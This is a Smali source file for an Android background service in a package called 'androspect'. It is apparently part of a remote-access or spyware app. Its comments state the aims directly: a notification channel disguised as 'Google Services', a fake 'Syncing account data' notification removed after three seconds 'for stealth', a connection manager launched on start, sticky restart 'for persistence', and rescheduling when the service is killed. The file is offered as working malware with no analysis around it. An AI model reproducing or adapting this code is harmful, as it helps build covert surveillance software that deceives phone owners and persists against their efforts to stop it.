.class public Landrospect/mine/king/androspect/MainService;
.super Landroid/app/Service;
.source "MainService.java"

# static fields
.field private static contextOfApplication:Landroid/content/Context;
.field private static final CHANNEL_ID:Ljava/lang/String; = "service_ch"

# direct methods
.method public constructor <init>()V
    .locals 0
    invoke-direct {p0}, Landroid/app/Service;-><init>()V
    return-void
.end method

.method public static getContextOfApplication()Landroid/content/Context;
    .locals 1
    sget-object v0, Landrospect/mine/king/androspect/MainService;->contextOfApplication:Landroid/content/Context;
    return-object v0
.end method

.method private createNotificationChannel()V
    .locals 4

    # Only needed on Android O (26) and above
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I
    const/16 v1, 0x1a
    if-lt v0, v1, :cond_return

    # Create channel with IMPORTANCE_MIN (no sound, no heads-up)
    new-instance v0, Landroid/app/NotificationChannel;
    const-string v1, "service_ch"
    const-string v2, "Google Services"
    const/4 v3, 0x1
    invoke-direct {v0, v1, v2, v3}, Landroid/app/NotificationChannel;-><init>(Ljava/lang/String;Ljava/lang/CharSequence;I)V

    # Configure channel for stealth
    const/4 v1, 0x0
    invoke-virtual {v0, v1}, Landroid/app/NotificationChannel;->setShowBadge(Z)V
    const/4 v1, 0x0
    invoke-virtual {v0, v1}, Landroid/app/NotificationChannel;->setSound(Landroid/net/Uri;Landroid/media/AudioAttributes;)V
    const/4 v1, 0x0
    invoke-virtual {v0, v1}, Landroid/app/NotificationChannel;->enableVibration(Z)V
    const/4 v1, 0x0
    invoke-virtual {v0, v1}, Landroid/app/NotificationChannel;->enableLights(Z)V
    const-string v1, "Required for background sync"
    invoke-virtual {v0, v1}, Landroid/app/NotificationChannel;->setDescription(Ljava/lang/String;)V

    # Register channel
    const-class v1, Landroid/app/NotificationManager;
    invoke-virtual {p0, v1}, Landrospect/mine/king/androspect/MainService;->getSystemService(Ljava/lang/Class;)Ljava/lang/Object;
    move-result-object v1
    check-cast v1, Landroid/app/NotificationManager;
    if-eqz v1, :cond_return
    invoke-virtual {v1, v0}, Landroid/app/NotificationManager;->createNotificationChannel(Landroid/app/NotificationChannel;)V

    :cond_return
    return-void
.end method


# virtual methods
.method public onBind(Landroid/content/Intent;)Landroid/os/IBinder;
    .locals 1
    .param p1, "intent"
    const/4 v0, 0x0
    return-object v0
.end method

.method public onCreate()V
    .locals 0
    invoke-super {p0}, Landroid/app/Service;->onCreate()V
    sput-object p0, Landrospect/mine/king/androspect/MainService;->contextOfApplication:Landroid/content/Context;
    invoke-direct {p0}, Landrospect/mine/king/androspect/MainService;->createNotificationChannel()V
    return-void
.end method

.method public onStartCommand(Landroid/content/Intent;II)I
    .locals 4
    .param p1, "intent"
    .param p2, "flags"
    .param p3, "startId"

    # Save context
    sput-object p0, Landrospect/mine/king/androspect/MainService;->contextOfApplication:Landroid/content/Context;

    # Android 8+ (API 26): Build foreground notification
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I
    const/16 v1, 0x1a
    if-lt v0, v1, :cond_start_connection

    # Build notification that looks like a system process
    new-instance v0, Landroid/app/Notification$Builder;
    const-string v1, "service_ch"
    invoke-direct {v0, p0, v1}, Landroid/app/Notification$Builder;-><init>(Landroid/content/Context;Ljava/lang/String;)V

    # Use system sync icon
    const v1, 0x108009a
    invoke-virtual {v0, v1}, Landroid/app/Notification$Builder;->setSmallIcon(I)Landroid/app/Notification$Builder;
    move-result-object v0

    # Not ongoing so user can dismiss
    const/4 v1, 0x0
    invoke-virtual {v0, v1}, Landroid/app/Notification$Builder;->setOngoing(Z)Landroid/app/Notification$Builder;
    move-result-object v0

    # Set title
    const-string v1, "Syncing account data"
    invoke-virtual {v0, v1}, Landroid/app/Notification$Builder;->setContentTitle(Ljava/lang/CharSequence;)Landroid/app/Notification$Builder;
    move-result-object v0

    # Build notification
    invoke-virtual {v0}, Landroid/app/Notification$Builder;->build()Landroid/app/Notification;
    move-result-object v2

    # Android 14+ (API 34): Must pass foregroundServiceType
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I
    const/16 v1, 0x22
    if-lt v0, v1, :cond_pre34

    # startForeground(1, notification, FOREGROUND_SERVICE_TYPE_SPECIAL_USE)
    const/4 v0, 0x1
    const/high16 v1, 0x40000000
    invoke-virtual {p0, v0, v2, v1}, Landroid/app/Service;->startForeground(ILandroid/app/Notification;I)V
    goto :cond_remove_notification

    :cond_pre34
    # startForeground(1, notification) for pre-34
    const/4 v0, 0x1
    invoke-virtual {p0, v0, v2}, Landroid/app/Service;->startForeground(ILandroid/app/Notification;)V

    :cond_remove_notification
    # Remove notification after 3 seconds for stealth
    new-instance v0, Landroid/os/Handler;
    invoke-virtual {p0}, Landrospect/mine/king/androspect/MainService;->getMainLooper()Landroid/os/Looper;
    move-result-object v1
    invoke-direct {v0, v1}, Landroid/os/Handler;-><init>(Landroid/os/Looper;)V

    new-instance v1, Landrospect/mine/king/androspect/MainService$1;
    invoke-direct {v1, p0}, Landrospect/mine/king/androspect/MainService$1;-><init>(Landrospect/mine/king/androspect/MainService;)V

    const-wide/16 v2, 0xbb8
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    :cond_start_connection
    # Start the connection manager
    invoke-static {p0}, Landrospect/mine/king/androspect/ConnectionManager;->startAsync(Landroid/content/Context;)V

    # Return START_STICKY for persistence
    const/4 v0, 0x1
    return v0
.end method

.method public onDestroy()V
    .locals 0
    invoke-super {p0}, Landroid/app/Service;->onDestroy()V
    # Schedule restart via WorkManager
    invoke-static {p0}, Landrospect/mine/king/androspect/RestartWorker;->scheduleRestart(Landroid/content/Context;)V
    return-void
.end method

.method public onTaskRemoved(Landroid/content/Intent;)V
    .locals 0
    .param p1, "rootIntent"
    invoke-super {p0, p1}, Landroid/app/Service;->onTaskRemoved(Landroid/content/Intent;)V
    invoke-static {p0}, Landrospect/mine/king/androspect/RestartWorker;->scheduleRestart(Landroid/content/Context;)V
    return-void
.end method
